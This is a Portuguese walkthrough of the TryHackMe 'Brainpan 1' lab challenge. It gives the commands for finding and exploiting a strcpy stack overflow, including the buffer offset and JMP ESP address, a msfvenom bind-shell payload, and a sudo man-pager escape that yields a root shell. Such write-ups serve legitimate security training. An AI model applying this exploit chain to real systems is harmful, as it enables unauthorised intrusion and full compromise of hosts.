# Brainpan 1

Sala: [Brainpan 1](https://tryhackme.com/room/brainpan) · Categoria: Challenge · Dificuldade: Hard

## Tarefa 1, pergunta 1 - Deploy the machine.

Inicie somente a **Lab Machine** da sala e use a Kali local conectada à VPN. Aguarde o endereço IP aparecer e confirme os serviços TCP. O alvo expõe o prompt de senha na porta 9999 e um servidor HTTP na 10000:

```bash
IP='<IP_DA_LAB_MACHINE>'
nmap -sC -sV -p9999,10000 "$IP"
nc -nv "$IP" 9999
```

Resposta: sem entrada; clique em **Check**.

## Tarefa 1, pergunta 2 - Gain initial access

1. Consulte `http://IP:10000/`. O diretório `/bin/` do mesmo servidor oferece `brainpan.exe`, o programa ligado ao prompt na porta 9999. Baixe-o para análise local e confira o tipo do arquivo:

   ```bash
   curl -fsS -o brainpan.exe "http://$IP:10000/bin/brainpan.exe"
   file brainpan.exe
   ```

2. No radare2, analise `sym._get_reply`. A função usa `strcpy` para copiar a entrada para um buffer que começa em `[ebp-0x208]`, sem limitar o tamanho. Entre o início do buffer e o endereço de retorno há `0x208 + 4 = 524` bytes. Procure o opcode `FF E4` (`JMP ESP`) no próprio executável e anote o endereço encontrado:

   ```bash
   r2 -A -q -c 'pdf @ sym._get_reply' brainpan.exe
   r2 -q -c '/x ffe4' brainpan.exe
   ```

   Na instância analisada, o `JMP ESP` está em `0x311712f3`. Confirme o endereço no arquivo que você baixou antes de usar o script. O executável é PE de 32 bits, mas o host é Linux e o processo roda sob Wine; gere, portanto, shellcode **Linux x86**. Um payload de bind shell evita depender de conexões de retorno à Kali por trás da VPN do Windows:

   ```bash
   msfvenom -p linux/x86/shell_bind_tcp LPORT=5555 \
     -b '\x00' -f raw -o brainpan_shellcode.bin
   python3 scripts/brainpan1_overflow.py "$IP" brainpan_shellcode.bin
   nc -nv "$IP" 5555
   ```

3. Na conexão obtida, execute `id`. O usuário inicial é `puck`. Mantenha essa sessão aberta para a próxima etapa. O bind shell atende uma conexão; **não faça uma varredura da porta 5555 antes do `nc`**, pois a própria varredura pode consumir a única conexão. Se a sessão terminar e a porta 9999 deixar de responder, reinicie a Lab Machine e repita o envio do payload.

Resposta: sem entrada; clique em **Check** após obter o shell.

## Tarefa 1, pergunta 3 - Escalate your privileges to root.

No shell de `puck`, `sudo -l` mostra que `/home/anansi/bin/anansi_util` pode ser executado como root sem senha. Chame-o sem argumentos para ver as ações; `manual [command]` abre uma página em `man`, cujo paginador permite executar um comando. Se o shell remoto não oferecer um terminal interativo, crie um pseudoterminal antes:

```bash
sudo -l
sudo /home/anansi/bin/anansi_util
script -qc /bin/bash /dev/null
export TERM=xterm
sudo /home/anansi/bin/anansi_util manual man
```

Dentro do paginador, digite `!id` e pressione Enter. A saída `uid=0(root)` confirma a elevação. O mesmo mecanismo aceita `!/bin/sh` para abrir um shell root. Pressione Enter para voltar ao paginador e `q` para sair. Marque a pergunta como concluída e encerre a Lab Machine.

Resposta: sem entrada; clique em **Check** após confirmar `uid=0(root)`.

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [brainpan1_overflow.py](scripts/brainpan1_overflow.py) | Constrói o buffer de 524 bytes, grava o endereço de `JMP ESP` em little endian e envia o shellcode Linux x86 sem byte nulo à porta 9999. |
